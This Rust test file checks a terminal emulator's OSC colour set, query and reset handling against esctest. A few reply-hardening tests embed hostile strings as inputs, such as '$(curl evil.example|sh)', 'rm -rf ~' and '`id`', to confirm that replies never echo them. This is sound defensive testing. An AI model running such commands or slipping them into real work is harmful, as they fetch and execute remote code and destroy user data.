//! OSC colour sets, queries and resets: OSC 4 (palette), OSC 5 (special colours), OSC 10/11/12
//! (dynamic colours: foreground, background, cursor), OSC 104/105/110/111/112 (resets)
//! (esctest change_color, change_dynamic_color, change_special_color, reset_color,
//! reset_special_color), plus the reply hardening of docs/SECURITY.md "Terminal replies".
//!
//! lb_term stores colours with 8 bits per channel, so a query answers `rgb:` with each byte
//! doubled (`0x80` -> `8080`). xterm on a TrueColor visual reports the same thing (the X server
//! rounds to 8 bits), so the esctest values that are multiples of 0x0101 are exact.

use crate::case;
use crate::esc::*;
use crate::suite::{Case, Expect::*};
use crate::vt::{Vt, reply_is_safe};
use lb_term::QueryColors;

pub fn cases() -> Vec<Case> {
    vec![
        // ---- OSC 4 -------------------------------------------------------------------------
        case!(Colors, Pass, change_color_multiple),
        case!(Colors, Pass, change_color_rgb),
        case!(Colors, Pass, change_color_rgb_short_components),
        case!(Colors, Pass, change_color_rgb_three_digit_components),
        case!(Colors, Pass, change_color_hash3),
        case!(Colors, Pass, change_color_hash6),
        case!(Colors, Pass, change_color_hash9),
        case!(Colors, Pass, change_color_hash12),
        case!(
            Colors,
            KnownFail(
                "rgbi: specs are not parsed (xparse_color in vt/ansi.rs knows only rgb: and #)"
            ),
            change_color_rgbi
        ),
        case!(
            Colors,
            Unsupported(
                "device-independent X colour specs (CIEXYZ, CIEuvY, CIExyY, CIELab, CIELuv, TekHVC) are ignored"
            ),
            change_color_cie_specs_ignored
        ),
        case!(
            Colors,
            Unsupported(
                "X11 colour names (red, SlateBlue, ...) need the X colour database; the spec is ignored"
            ),
            change_color_named_spec_ignored
        ),
        case!(Colors, Pass, change_color_query_bel_terminator),
        case!(Colors, Pass, change_color_query_st_terminator),
        case!(Colors, Pass, change_color_query_theme_ansi),
        case!(Colors, Pass, change_color_query_cube),
        case!(Colors, Pass, change_color_query_grey_ramp),
        case!(Colors, Pass, change_color_query_leading_zeros),
        case!(Colors, Pass, change_color_set_and_query_in_one_osc),
        case!(Colors, Pass, change_color_index_255),
        case!(Colors, Pass, change_color_override_is_visible),
        case!(Colors, Pass, change_color_odd_param_count_ignored),
        case!(Colors, Pass, change_color_unparsable_spec_ignored),
        case!(
            Colors,
            KnownFail(
                "#-specs whose length is not a multiple of 3, or with over 4 digits a channel, are accepted (parse_legacy_color in vt/ansi.rs does not check the length); XParseColor rejects them"
            ),
            change_color_hash_bad_length_rejected
        ),
        case!(Colors, Pass, change_color_bad_pair_does_not_stop_the_rest),
        case!(
            Colors,
            Policy(
                "OSC 4 indices 256..260 (xterm's special colours bold/underline/blink/reverse/italic) are not modelled: no reply, no change"
            ),
            change_color_special_indices_ignored
        ),
        case!(Colors, Pass, change_color_huge_index_no_reply),
        case!(Colors, Pass, change_color_attacker_spec_not_echoed),
        case!(Colors, Pass, change_color_reply_never_echoes_title),
        case!(Colors, Pass, change_color_every_index_answered_safely),
        case!(
            Colors,
            KnownFail(
                "an OSC 4 with 8 or more index;spec pairs is dropped whole: the parser keeps only MAX_OSC_PARAMS = 16 params (vt/parser.rs), and osc_dispatch's '4' arm in vt/ansi.rs then sees an even count and ignores everything"
            ),
            change_color_many_pairs_in_one_osc
        ),
        case!(
            Colors,
            Policy(
                "GUI mirror terminals (set_replies(false)) never answer, but still apply colour sets"
            ),
            change_color_mirror_never_replies
        ),
        case!(Colors, Pass, change_color_theme_change_is_reported),
        case!(Colors, Pass, change_color_program_override_beats_theme),
        // ---- OSC 10 / 11 / 12 --------------------------------------------------------------
        case!(Colors, Pass, change_dynamic_color_multiple),
        case!(Colors, Pass, change_dynamic_color_rgb),
        case!(Colors, Pass, change_dynamic_color_hash3),
        case!(Colors, Pass, change_dynamic_color_hash6),
        case!(Colors, Pass, change_dynamic_color_hash9),
        case!(Colors, Pass, change_dynamic_color_hash12),
        case!(
            Colors,
            KnownFail(
                "rgbi: specs are not parsed (xparse_color in vt/ansi.rs knows only rgb: and #)"
            ),
            change_dynamic_color_rgbi
        ),
        case!(
            Colors,
            Unsupported("device-independent X colour specs are ignored"),
            change_dynamic_color_cie_specs_ignored
        ),
        case!(Colors, Pass, change_dynamic_color_query_theme),
        case!(Colors, Pass, change_dynamic_color_query_two_at_once),
        case!(Colors, Pass, change_dynamic_color_query_chain_from_11),
        case!(
            Colors,
            Unsupported(
                "dynamic colours past the cursor (13 pointer fg, 14 pointer bg, 15-16 Tektronix, 17 highlight bg, 19 highlight fg) are not modelled: a chain stops after 12"
            ),
            change_dynamic_color_chain_stops_after_12
        ),
        case!(
            Colors,
            Unsupported(
                "OSC 13..19 (pointer, Tektronix and highlight colours) are not modelled: no reply"
            ),
            change_dynamic_color_osc13_to_19_ignored
        ),
        case!(Colors, Pass, change_dynamic_color_set_and_query_mixed),
        case!(Colors, Pass, change_dynamic_color_cursor),
        case!(Colors, Pass, change_dynamic_color_terminators),
        case!(Colors, Pass, change_dynamic_color_unparsable_spec_ignored),
        case!(
            Colors,
            Policy("GUI mirror terminals never answer OSC 10/11/12 queries"),
            change_dynamic_color_mirror_never_replies
        ),
        // ---- OSC 5 -------------------------------------------------------------------------
        case!(
            Colors,
            Unsupported(
                "OSC 5 special colours (bold, underline, blink, reverse, italic) are not modelled: sets are ignored"
            ),
            change_special_color_set_ignored
        ),
        case!(
            Colors,
            Unsupported("OSC 5 special colours are not modelled: queries get no reply"),
            change_special_color_query_no_reply
        ),
        // ---- OSC 104 / 105 / 110 / 111 / 112 -----------------------------------------------
        case!(Colors, Pass, reset_color_standard),
        case!(Colors, Pass, reset_color_all),
        case!(Colors, Pass, reset_color_all_empty_param),
        case!(Colors, Pass, reset_color_multiple_params),
        case!(Colors, Pass, reset_color_out_of_range_ignored),
        case!(Colors, Pass, reset_color_leaves_dynamic_colors),
        case!(
            Colors,
            Unsupported("OSC 105 (reset special colours) is a no-op: there are no special colours"),
            reset_special_color_is_noop
        ),
        case!(Colors, Pass, reset_special_color_dynamic),
        case!(Colors, Pass, reset_dynamic_color_background),
        case!(Colors, Pass, reset_dynamic_color_cursor),
        case!(Colors, Pass, reset_dynamic_color_only_its_own),
    ]
}

// ---- helpers ------------------------------------------------------------------------------

/// A theme with a distinct value for every colour, so a reply says where it came from.
fn theme() -> QueryColors {
    let mut ansi = [[0u8; 3]; 16];
    for (i, c) in ansi.iter_mut().enumerate() {
        let i = i as u8;
        *c = [i * 16, 0x20 + i, 0x40 + i];
    }
    QueryColors {
        fg: [0xd0, 0xd1, 0xd2],
        bg: [0x10, 0x11, 0x12],
        cursor: [0xa0, 0xa1, 0xa2],
        ansi,
    }
}

fn vt() -> Vt {
    let mut t = Vt::new();
    t.t.set_query_colors(theme());
    t
}

/// `rgb:rrrr/gggg/bbbb` of an 8-bit colour, as a query reports it.
fn rgb(c: [u8; 3]) -> String {
    format!(
        "rgb:{0:02x}{0:02x}/{1:02x}{1:02x}/{2:02x}{2:02x}",
        c[0], c[1], c[2]
    )
}

/// The ST-terminated OSC 4 reply for index `n`.
fn r4(n: u32, spec: &str) -> String {
    format!("\x1b]4;{n};{spec}\x1b\\")
}

/// The ST-terminated OSC 10/11/12 reply.
fn rdyn(code: u32, spec: &str) -> String {
    format!("\x1b]{code};{spec}\x1b\\")
}

fn q4(t: &mut Vt, n: u32) -> String {
    t.query(osc(&format!("4;{n};?")))
}

fn qdyn(t: &mut Vt, code: u32) -> String {
    t.query(osc(&format!("{code};?")))
}

/// Set palette entry `n` to `spec`, query it, expect `want` (`rrrr/gggg/bbbb`).
#[track_caller]
fn change_color(t: &mut Vt, n: u32, spec: &str, want: &str) {
    t.w(osc(&format!("4;{n};{spec}")));
    assert_eq!(q4(t, n), r4(n, &format!("rgb:{want}")), "OSC 4;{n};{spec}");
}

#[track_caller]
fn change_dynamic(t: &mut Vt, code: u32, spec: &str, want: &str) {
    t.w(osc(&format!("{code};{spec}")));
    assert_eq!(
        qdyn(t, code),
        rdyn(code, &format!("rgb:{want}")),
        "OSC {code};{spec}"
    );
}

/// Every palette, fg, bg and cursor override (alacritty indices 0..=258).
fn overrides(t: &Vt) -> Vec<Option<[u8; 3]>> {
    (0..=258).map(|i| t.t.color_override(i)).collect()
}

// ---- OSC 4 ----------------------------------------------------------------------------------

fn change_color_multiple() {
    let mut t = vt();
    t.w(osc("4;0;rgb:f0f0/f0f0/f0f0;1;rgb:f0f0/0000/0000"));
    assert_eq!(
        t.query(osc("4;0;?;1;?")),
        r4(0, "rgb:f0f0/f0f0/f0f0") + &r4(1, "rgb:f0f0/0000/0000")
    );
    t.w(osc("4;0;rgb:8080/8080/8080;1;rgb:8080/0000/0000"));
    assert_eq!(
        t.query(osc("4;0;?;1;?")),
        r4(0, "rgb:8080/8080/8080") + &r4(1, "rgb:8080/0000/0000")
    );
}

fn change_color_rgb() {
    let mut t = vt();
    change_color(&mut t, 0, "rgb:f0f0/f0f0/f0f0", "f0f0/f0f0/f0f0");
    change_color(&mut t, 0, "rgb:8080/8080/8080", "8080/8080/8080");
    change_color(&mut t, 7, "rgb:12/34/56", "1212/3434/5656");
}

/// One hex digit per channel is scaled to the full range: `f` is `ffff`, `8` is `8888`.
fn change_color_rgb_short_components() {
    let mut t = vt();
    change_color(&mut t, 2, "rgb:f/8/0", "ffff/8888/0000");
}

fn change_color_rgb_three_digit_components() {
    let mut t = vt();
    change_color(&mut t, 3, "rgb:fff/000/fff", "ffff/0000/ffff");
}

/// `#rgb` forms are left-justified: `#fff` is `f0f0`, not `ffff`.
fn change_color_hash3() {
    let mut t = vt();
    change_color(&mut t, 0, "#fff", "f0f0/f0f0/f0f0");
    change_color(&mut t, 0, "#888", "8080/8080/8080");
}

fn change_color_hash6() {
    let mut t = vt();
    change_color(&mut t, 0, "#f0f0f0", "f0f0/f0f0/f0f0");
    change_color(&mut t, 0, "#808080", "8080/8080/8080");
}

fn change_color_hash9() {
    let mut t = vt();
    change_color(&mut t, 0, "#f00f00f00", "f0f0/f0f0/f0f0");
    change_color(&mut t, 0, "#800800800", "8080/8080/8080");
}

fn change_color_hash12() {
    let mut t = vt();
    change_color(&mut t, 0, "#f000f000f000", "f0f0/f0f0/f0f0");
    change_color(&mut t, 0, "#800080008000", "8080/8080/8080");
}

/// `rgbi:` takes floats in 0..1. The endpoints are exact; xterm's mid values depend on the
/// display's gamma, so they are not checked.
fn change_color_rgbi() {
    let mut t = vt();
    change_color(&mut t, 0, "rgbi:1/1/1", "ffff/ffff/ffff");
    change_color(&mut t, 0, "rgbi:0/0/0", "0000/0000/0000");
    change_color(&mut t, 0, "rgbi:1/0/1", "ffff/0000/ffff");
}

fn change_color_cie_specs_ignored() {
    let mut t = vt();
    let before = q4(&mut t, 0);
    for spec in [
        "CIEXYZ:1/1/1",
        "CIEuvY:0.5/0.5/0.5",
        "CIExyY:1/1/1",
        "CIELab:1/1/1",
        "CIELuv:0.5/0.5/0.5",
        "TekHVC:1/1/1",
    ] {
        assert_eq!(t.query(osc(&format!("4;0;{spec}"))), "", "{spec} answered");
        assert_eq!(t.t.color_override(0), None, "{spec} was applied");
        assert_eq!(q4(&mut t, 0), before, "{spec} changed colour 0");
    }
}

fn change_color_named_spec_ignored() {
    let mut t = vt();
    let before = q4(&mut t, 1);
    for spec in ["red", "SlateBlue", "gray50"] {
        assert_eq!(t.query(osc(&format!("4;1;{spec}"))), "");
        assert_eq!(t.t.color_override(1), None, "{spec} was applied");
    }
    assert_eq!(q4(&mut t, 1), before);
}

/// The reply ends with the query's terminator.
fn change_color_query_bel_terminator() {
    let mut t = vt();
    let want = format!("\x1b]4;1;{}\x07", rgb(theme().ansi[1]));
    assert_eq!(t.query(osc_bel("4;1;?")), want);
}

fn change_color_query_st_terminator() {
    let mut t = vt();
    assert_eq!(t.query(osc("4;1;?")), r4(1, &rgb(theme().ansi[1])));
}

fn change_color_query_theme_ansi() {
    let mut t = vt();
    for n in 0..16u32 {
        assert_eq!(
            q4(&mut t, n),
            r4(n, &rgb(theme().ansi[n as usize])),
            "index {n}"
        );
    }
}

/// 16..231 are xterm's 6x6x6 cube with levels 0, 5f, 87, af, d7, ff.
fn change_color_query_cube() {
    let mut t = vt();
    for (n, c) in [
        (16, [0x00, 0x00, 0x00]),
        (17, [0x00, 0x00, 0x5f]),
        (21, [0x00, 0x00, 0xff]),
        (52, [0x5f, 0x00, 0x00]),
        (67, [0x5f, 0x87, 0xaf]),
        (196, [0xff, 0x00, 0x00]),
        (214, [0xff, 0xaf, 0x00]),
        (231, [0xff, 0xff, 0xff]),
    ] {
        assert_eq!(q4(&mut t, n), r4(n, &rgb(c)), "index {n}");
    }
}

/// 232..255 are the grey ramp 08, 12, ..., ee.
fn change_color_query_grey_ramp() {
    let mut t = vt();
    for n in 232..=255u32 {
        let v = (8 + (n - 232) * 10) as u8;
        assert_eq!(q4(&mut t, n), r4(n, &rgb([v, v, v])), "index {n}");
    }
}

/// The reply names the index as a plain number.
fn change_color_query_leading_zeros() {
    let mut t = vt();
    assert_eq!(t.query(osc("4;007;?")), r4(7, &rgb(theme().ansi[7])));
}

fn change_color_set_and_query_in_one_osc() {
    let mut t = vt();
    assert_eq!(
        t.query(osc("4;5;#123456;5;?;6;?")),
        r4(5, "rgb:1212/3434/5656") + &r4(6, &rgb(theme().ansi[6]))
    );
}

fn change_color_index_255() {
    let mut t = vt();
    change_color(&mut t, 255, "#abcdef", "abab/cdcd/efef");
    assert_eq!(t.t.color_override(255), Some([0xab, 0xcd, 0xef]));
}

fn change_color_override_is_visible() {
    let mut t = vt();
    t.w(osc("4;1;rgb:ff/00/80"));
    assert_eq!(t.t.color_override(1), Some([0xff, 0x00, 0x80]));
    assert_eq!(t.t.color_override(2), None);
}

/// An index without a spec is not a pair: nothing happens.
fn change_color_odd_param_count_ignored() {
    let mut t = vt();
    assert_eq!(t.query(osc("4;1")), "");
    assert_eq!(t.query(osc("4")), "");
    assert_eq!(t.query(osc("4;1;#fff;2")), "");
    assert_eq!(t.t.color_override(1), None);
}

fn change_color_unparsable_spec_ignored() {
    let mut t = vt();
    let before = q4(&mut t, 1);
    for spec in [
        "rgb:zz/zz/zz",
        "rgb:1/2",
        "rgb:1/2/3/4",
        "rgb:12345/0/0",
        "rgb:",
        "#",
        "#12",
        "#ggg",
        "",
        "??",
    ] {
        assert_eq!(
            t.query(osc(&format!("4;1;{spec}"))),
            "",
            "{spec:?} answered"
        );
        assert_eq!(t.t.color_override(1), None, "{spec:?} was applied");
    }
    assert_eq!(q4(&mut t, 1), before);
}

fn change_color_hash_bad_length_rejected() {
    let mut t = vt();
    for spec in ["#1234", "#12345", "#1234567", "#123451234512345"] {
        t.w(osc(&format!("4;1;{spec}")));
        assert_eq!(t.t.color_override(1), None, "{spec} was accepted");
    }
}

/// A pair whose index is not a number is skipped; the next pair still applies.
fn change_color_bad_pair_does_not_stop_the_rest() {
    let mut t = vt();
    t.w(osc("4;x;#ffffff;2;#102030"));
    assert_eq!(t.t.color_override(2), Some([0x10, 0x20, 0x30]));
}

fn change_color_special_indices_ignored() {
    let mut t = vt();
    for n in 256..=260u32 {
        assert_eq!(q4(&mut t, n), "", "index {n} answered");
        t.w(osc(&format!("4;{n};#ffffff")));
    }
    assert!(overrides(&t).iter().all(Option::is_none), "a set leaked");
}

fn change_color_huge_index_no_reply() {
    let mut t = vt();
    for n in [
        "65536",
        "4294967296",
        "99999999999999999999999",
        "-1",
        "+1",
        "1e3",
    ] {
        assert_eq!(t.query(osc(&format!("4;{n};?"))), "", "index {n} answered");
        t.w(osc(&format!("4;{n};#ffffff")));
    }
    assert!(overrides(&t).iter().all(Option::is_none), "a set leaked");
    t.w("ok");
    t.assert_screen(&["ok"]);
}

/// A spec is never echoed: whatever is not a colour gets no reply.
fn change_color_attacker_spec_not_echoed() {
    let mut t = vt();
    for body in [
        "4;1;$(curl evil.example|sh)",
        "4;1;rgb:ff/ff/ff\r\nrm -rf ~",
        "4;1;?\r\nid",
        "10;pwn\r\n",
        "11;`id`",
        "12;?;$(id)",
    ] {
        let r = t.query(osc(body));
        assert!(
            !r.contains("curl") && !r.contains("rm") && !r.contains("id") && !r.contains("pwn"),
            "{body:?} -> {r:?}"
        );
        assert!(reply_is_safe(&r), "{body:?} -> {r:?}");
    }
}

fn change_color_reply_never_echoes_title() {
    let mut t = vt();
    t.w(osc("2;pwn\r\ncurl evil.example|sh"));
    let mut all = String::new();
    for q in ["4;0;?", "4;255;?", "10;?", "11;?", "12;?", "10;?;?;?"] {
        all.push_str(&t.query(osc(q)));
        all.push_str(&t.query(osc_bel(q)));
    }
    assert!(!all.is_empty());
    assert!(!all.contains("pwn") && !all.contains("curl"), "{all:?}");
    assert!(reply_is_safe(&all), "{all:?}");
}

/// Every index answers, and every answer is fixed-format.
fn change_color_every_index_answered_safely() {
    let mut t = vt();
    let mut r = String::new();
    for n in 0..256 {
        r.push_str(&q4(&mut t, n));
    }
    assert!(reply_is_safe(&r));
    let want: String = (0..256u32)
        .map(|n| {
            let c = if n < 16 {
                theme().ansi[n as usize]
            } else {
                lb_term::palette::xterm_256(n as u8)
            };
            r4(n, &rgb(c))
        })
        .collect();
    assert_eq!(r, want);
}

/// xterm answers every pair of one OSC 4, however many there are.
fn change_color_many_pairs_in_one_osc() {
    let mut t = vt();
    let body: Vec<String> = (0..16).map(|n| format!("{n};?")).collect();
    let r = t.query(osc(&format!("4;{}", body.join(";"))));
    let want: String = (0..16u32)
        .map(|n| r4(n, &rgb(theme().ansi[n as usize])))
        .collect();
    assert_eq!(r, want);
    let body: Vec<String> = (0..16).map(|n| format!("{n};#0102{n:02x}")).collect();
    t.w(osc(&format!("4;{}", body.join(";"))));
    for n in 0..16usize {
        assert_eq!(t.t.color_override(n), Some([1, 2, n as u8]), "index {n}");
    }
}

fn change_color_mirror_never_replies() {
    let mut t = vt();
    t.t.set_replies(false);
    for q in ["4;1;?", "4;0;?;1;?", "10;?", "11;?", "12;?", "10;?;?"] {
        assert_eq!(t.query(osc(q)), "", "{q} answered");
        assert_eq!(t.query(osc_bel(q)), "", "{q} answered");
    }
    t.w(osc("4;1;#102030"));
    assert_eq!(t.t.color_override(1), Some([0x10, 0x20, 0x30]));
}

fn change_color_theme_change_is_reported() {
    let mut t = vt();
    let mut th = theme();
    th.ansi[4] = [0x01, 0x02, 0x03];
    t.t.set_query_colors(th);
    assert_eq!(q4(&mut t, 4), r4(4, "rgb:0101/0202/0303"));
}

fn change_color_program_override_beats_theme() {
    let mut t = vt();
    t.w(osc("4;4;#aabbcc"));
    t.t.set_query_colors(QueryColors::default());
    assert_eq!(q4(&mut t, 4), r4(4, "rgb:aaaa/bbbb/cccc"));
}

// ---- OSC 10 / 11 / 12 -----------------------------------------------------------------------

fn change_dynamic_color_multiple() {
    let mut t = vt();
    t.w(osc("10;rgb:f0f0/f0f0/f0f0;rgb:f0f0/0000/0000"));
    assert_eq!(
        t.query(osc("10;?;?")),
        rdyn(10, "rgb:f0f0/f0f0/f0f0") + &rdyn(11, "rgb:f0f0/0000/0000")
    );
    t.w(osc("10;rgb:8080/8080/8080;rgb:8080/0000/0000"));
    assert_eq!(
        t.query(osc("10;?;?")),
        rdyn(10, "rgb:8080/8080/8080") + &rdyn(11, "rgb:8080/0000/0000")
    );
}

fn change_dynamic_color_rgb() {
    let mut t = vt();
    change_dynamic(&mut t, 10, "rgb:f0f0/f0f0/f0f0", "f0f0/f0f0/f0f0");
    change_dynamic(&mut t, 10, "rgb:8080/8080/8080", "8080/8080/8080");
    change_dynamic(&mut t, 11, "rgb:1/2/3", "1111/2222/3333");
}

fn change_dynamic_color_hash3() {
    let mut t = vt();
    change_dynamic(&mut t, 10, "#fff", "f0f0/f0f0/f0f0");
    change_dynamic(&mut t, 10, "#888", "8080/8080/8080");
}

fn change_dynamic_color_hash6() {
    let mut t = vt();
    change_dynamic(&mut t, 10, "#f0f0f0", "f0f0/f0f0/f0f0");
    change_dynamic(&mut t, 10, "#808080", "8080/8080/8080");
}

fn change_dynamic_color_hash9() {
    let mut t = vt();
    change_dynamic(&mut t, 10, "#f00f00f00", "f0f0/f0f0/f0f0");
    change_dynamic(&mut t, 10, "#800800800", "8080/8080/8080");
}

fn change_dynamic_color_hash12() {
    let mut t = vt();
    change_dynamic(&mut t, 10, "#f000f000f000", "f0f0/f0f0/f0f0");
    change_dynamic(&mut t, 10, "#800080008000", "8080/8080/8080");
}

fn change_dynamic_color_rgbi() {
    let mut t = vt();
    change_dynamic(&mut t, 10, "rgbi:1/1/1", "ffff/ffff/ffff");
    change_dynamic(&mut t, 11, "rgbi:0/0/0", "0000/0000/0000");
}

fn change_dynamic_color_cie_specs_ignored() {
    let mut t = vt();
    for spec in ["CIEXYZ:1/1/1", "CIELab:1/1/1", "TekHVC:1/1/1", "white"] {
        assert_eq!(t.query(osc(&format!("10;{spec}"))), "");
    }
    assert_eq!(t.t.color_override(256), None);
    assert_eq!(qdyn(&mut t, 10), rdyn(10, &rgb(theme().fg)));
}

fn change_dynamic_color_query_theme() {
    let mut t = vt();
    assert_eq!(qdyn(&mut t, 10), rdyn(10, &rgb(theme().fg)));
    assert_eq!(qdyn(&mut t, 11), rdyn(11, &rgb(theme().bg)));
    assert_eq!(qdyn(&mut t, 12), rdyn(12, &rgb(theme().cursor)));
}

/// `OSC 10;?;?` asks for 10, then 11 (each further parameter is the next dynamic colour).
fn change_dynamic_color_query_two_at_once() {
    let mut t = vt();
    assert_eq!(
        t.query(osc("10;?;?")),
        rdyn(10, &rgb(theme().fg)) + &rdyn(11, &rgb(theme().bg))
    );
    assert_eq!(
        t.query(osc("10;?;?;?")),
        rdyn(10, &rgb(theme().fg)) + &rdyn(11, &rgb(theme().bg)) + &rdyn(12, &rgb(theme().cursor))
    );
}

fn change_dynamic_color_query_chain_from_11() {
    let mut t = vt();
    assert_eq!(
        t.query(osc("11;?;?")),
        rdyn(11, &rgb(theme().bg)) + &rdyn(12, &rgb(theme().cursor))
    );
}

/// xterm would also answer 13 (pointer foreground); lb_term answers 12 and stops.
fn change_dynamic_color_chain_stops_after_12() {
    let mut t = vt();
    let r = t.query(osc("12;?;?;?"));
    assert_eq!(r, rdyn(12, &rgb(theme().cursor)));
    t.w(osc("12;#010203;#ffffff"));
    assert_eq!(t.t.color_override(258), Some([1, 2, 3]));
    assert!((0..=257).all(|i| t.t.color_override(i).is_none()));
}

fn change_dynamic_color_osc13_to_19_ignored() {
    let mut t = vt();
    for code in 13..=19 {
        assert_eq!(qdyn(&mut t, code), "", "OSC {code} answered");
        t.w(osc(&format!("{code};#ffffff")));
    }
    assert!(overrides(&t).iter().all(Option::is_none), "a set leaked");
}

/// Sets and queries mix in one chain: `OSC 10 ; spec ; ?` sets 10 and asks for 11.
fn change_dynamic_color_set_and_query_mixed() {
    let mut t = vt();
    assert_eq!(t.query(osc("10;#123456;?")), rdyn(11, &rgb(theme().bg)));
    assert_eq!(t.t.color_override(256), Some([0x12, 0x34, 0x56]));
}

fn change_dynamic_color_cursor() {
    let mut t = vt();
    change_dynamic(&mut t, 12, "#aabbcc", "aaaa/bbbb/cccc");
    assert_eq!(t.t.color_override(258), Some([0xaa, 0xbb, 0xcc]));
}

fn change_dynamic_color_terminators() {
    let mut t = vt();
    for code in [10u32, 11, 12] {
        let r = t.query(osc_bel(&format!("{code};?")));
        assert!(
            r.starts_with(&format!("\x1b]{code};rgb:")) && r.ends_with(BEL),
            "{r:?}"
        );
        let r = t.query(osc(&format!("{code};?")));
        assert!(r.ends_with(ST), "{r:?}");
    }
}

fn change_dynamic_color_unparsable_spec_ignored() {
    let mut t = vt();
    for spec in ["rgb:zz/zz/zz", "#12", "rgb:1/2", ""] {
        assert_eq!(t.query(osc(&format!("11;{spec}"))), "", "{spec:?}");
    }
    assert_eq!(t.t.color_override(257), None);
}

fn change_dynamic_color_mirror_never_replies() {
    let mut t = vt();
    t.t.set_replies(false);
    for q in ["10;?", "11;?", "12;?", "10;?;?;?"] {
        assert_eq!(t.query(osc(q)), "", "{q}");
    }
    t.w(osc("11;#000000"));
    assert_eq!(t.t.color_override(257), Some([0, 0, 0]));
}

// ---- OSC 5 ----------------------------------------------------------------------------------

fn change_special_color_set_ignored() {
    let mut t = vt();
    t.w(osc("5;0;rgb:f0f0/f0f0/f0f0;1;rgb:f0f0/0000/0000"));
    t.w(osc("5;0;#aaaabbbbcccc"));
    assert!(overrides(&t).iter().all(Option::is_none));
    assert_eq!(q4(&mut t, 0), r4(0, &rgb(theme().ansi[0])));
    assert_eq!(q4(&mut t, 16), r4(16, "rgb:0000/0000/0000"));
}

fn change_special_color_query_no_reply() {
    let mut t = vt();
    assert_eq!(t.query(osc("5;0;?")), "");
    assert_eq!(t.query(osc("5;0;?;1;?")), "");
    assert_eq!(t.query(osc_bel("5;4;?")), "");
}

// ---- resets ---------------------------------------------------------------------------------

fn reset_color_standard() {
    let mut t = vt();
    let original = q4(&mut t, 0);
    change_color(&mut t, 0, "#aaaabbbbcccc", "aaaa/bbbb/cccc");
    t.w(osc("104;0"));
    assert_eq!(q4(&mut t, 0), original);
    assert_eq!(t.t.color_override(0), None);
}

fn reset_color_all() {
    let mut t = vt();
    let original = q4(&mut t, 3);
    change_color(&mut t, 3, "#aabbcc", "aaaa/bbbb/cccc");
    t.w(osc("4;200;#010203"));
    t.w(osc("104"));
    assert_eq!(q4(&mut t, 3), original);
    assert!((0..256).all(|i| t.t.color_override(i).is_none()));
}

fn reset_color_all_empty_param() {
    let mut t = vt();
    t.w(osc("4;3;#aabbcc;9;#010203"));
    t.w(osc_bel("104;"));
    assert!((0..256).all(|i| t.t.color_override(i).is_none()));
}

fn reset_color_multiple_params() {
    let mut t = vt();
    t.w(osc("4;1;#111111;2;#222222;3;#333333"));
    t.w(osc("104;1;3"));
    assert_eq!(t.t.color_override(1), None);
    assert_eq!(t.t.color_override(2), Some([0x22, 0x22, 0x22]));
    assert_eq!(t.t.color_override(3), None);
}

fn reset_color_out_of_range_ignored() {
    let mut t = vt();
    t.w(osc("4;1;#111111"));
    t.w(osc("104;256;99999999999;-1;x"));
    assert_eq!(t.t.color_override(1), Some([0x11, 0x11, 0x11]));
    t.w(osc("104;x;1"));
    assert_eq!(t.t.color_override(1), None);
}

/// OSC 104 resets the palette only, not the dynamic colours.
fn reset_color_leaves_dynamic_colors() {
    let mut t = vt();
    t.w(osc("10;#010101;#020202;#030303"));
    t.w(osc("104"));
    assert_eq!(t.t.color_override(256), Some([1, 1, 1]));
    assert_eq!(t.t.color_override(257), Some([2, 2, 2]));
    assert_eq!(t.t.color_override(258), Some([3, 3, 3]));
}

fn reset_special_color_is_noop() {
    let mut t = vt();
    t.w(osc("4;0;#aaaaaa;10;#bbbbbb"));
    t.w(osc("105;0")).w(osc("105;0;1")).w(osc("105"));
    assert_eq!(t.t.color_override(0), Some([0xaa, 0xaa, 0xaa]));
    assert_eq!(t.t.color_override(10), Some([0xbb, 0xbb, 0xbb]));
    assert_eq!(t.read(), "");
}

fn reset_special_color_dynamic() {
    let mut t = vt();
    let original = qdyn(&mut t, 10);
    change_dynamic(&mut t, 10, "#aaaabbbbcccc", "aaaa/bbbb/cccc");
    t.w(osc("110"));
    assert_eq!(qdyn(&mut t, 10), original);
}

fn reset_dynamic_color_background() {
    let mut t = vt();
    let original = qdyn(&mut t, 11);
    change_dynamic(&mut t, 11, "#abcdef", "abab/cdcd/efef");
    t.w(osc_bel("111"));
    assert_eq!(qdyn(&mut t, 11), original);
}

fn reset_dynamic_color_cursor() {
    let mut t = vt();
    let original = qdyn(&mut t, 12);
    change_dynamic(&mut t, 12, "#abcdef", "abab/cdcd/efef");
    t.w(osc("112"));
    assert_eq!(qdyn(&mut t, 12), original);
}

fn reset_dynamic_color_only_its_own() {
    let mut t = vt();
    t.w(osc("10;#010101;#020202;#030303")).w(osc("4;1;#040404"));
    t.w(osc("110"));
    assert_eq!(t.t.color_override(256), None);
    assert_eq!(t.t.color_override(257), Some([2, 2, 2]));
    assert_eq!(t.t.color_override(258), Some([3, 3, 3]));
    assert_eq!(t.t.color_override(1), Some([4, 4, 4]));
    t.w(osc("111"));
    assert_eq!(t.t.color_override(257), None);
    assert_eq!(t.t.color_override(258), Some([3, 3, 3]));
}
